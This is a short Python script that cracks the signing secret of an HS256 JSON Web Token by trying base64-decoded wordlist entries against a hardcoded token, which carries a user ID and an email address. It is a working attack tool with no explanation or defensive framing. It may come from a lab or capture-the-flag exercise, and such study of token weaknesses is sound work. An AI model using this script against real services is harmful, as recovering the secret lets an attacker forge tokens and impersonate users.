import jwt
import base64

# === Configuration ===
jwt_token = "eyJhbGciOiJIUzI1NiJ9.eyJ1c2VySWQiOjIsInN1YiI6InRlYWNoZXJAZ21haWwuY29tIiwiaWF0IjoxNzU2NDU4NDY3LCJleHAiOjE3NTY0NzY0Njd9.7ysMGOTbotPJNcm33rhKiVP5LYHqI-JqTbf0sC7nIKU"
wordlist_path = "wordlist.txt"  # Replace with your own wordlist

# Try brute-force
with open(wordlist_path, "r") as f:
    for line in f:
        secret = line.strip()
        try:
            key_bytes = base64.b64decode(secret)
            decoded = jwt.decode(jwt_token, key_bytes, algorithms=["HS256"])
            print(f"[+] Secret Found: {secret}")
            print(f"[+] Payload: {decoded}")
            break
        except Exception as e:
            print(f"[-] Error with secret '{secret}': {e}")
